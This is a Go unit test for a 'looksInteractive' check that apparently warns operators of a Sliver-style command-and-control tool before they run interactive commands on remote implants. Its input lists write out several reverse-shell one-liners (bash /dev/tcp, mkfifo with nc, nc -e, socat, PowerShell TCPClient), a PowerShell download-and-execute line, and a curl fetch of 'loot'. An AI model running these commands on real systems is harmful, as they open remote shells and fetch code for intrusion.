package main

import "testing"

// looksInteractive gates the Sliver-style OpSec warning on the `run` command.
// It must flag interactive sessions and reverse/bind shells (which need a PTY
// the store-and-forward mesh cannot provide, and are loud), while leaving plain
// one-shot commands alone.
func TestLooksInteractive(t *testing.T) {
	interactive := []string{
		"bash",
		"/bin/bash",
		"sh",
		"zsh",
		"powershell",
		"pwsh",
		"cmd.exe",
		"python3",
		"bash -i",
		"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
		"python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
		"socat exec:'bash -li',pty,stderr tcp:10.0.0.1:4444",
		"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4444 >/tmp/f",
		"nc -e /bin/sh 10.0.0.1 4444",
		"ncat -e /bin/bash 10.0.0.1 4444",
		"powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://x/a')\"",
		"powershell $c=New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444)",
	}
	for _, cmd := range interactive {
		if ok, why := looksInteractive(cmd); !ok {
			t.Errorf("looksInteractive(%q) = false; want true", cmd)
		} else if why == "" {
			t.Errorf("looksInteractive(%q) flagged but returned empty reason", cmd)
		}
	}

	oneshot := []string{
		"whoami",
		"id",
		"hostname",
		"cat /etc/os-release",
		"ps aux",
		"ls -la /root",
		"uname -a",
		"python3 -c 'print(1+1)'",
		"powershell -command Get-Process",
		"powershell -enc ZQBjAGgAbwA=",
		"cmd.exe /c dir",
		"sh -c 'echo hi'",
		"curl http://10.0.0.1/loot -o /tmp/loot",
		"",
		"   ",
	}
	for _, cmd := range oneshot {
		if ok, why := looksInteractive(cmd); ok {
			t.Errorf("looksInteractive(%q) = true (%q); want false", cmd, why)
		}
	}
}
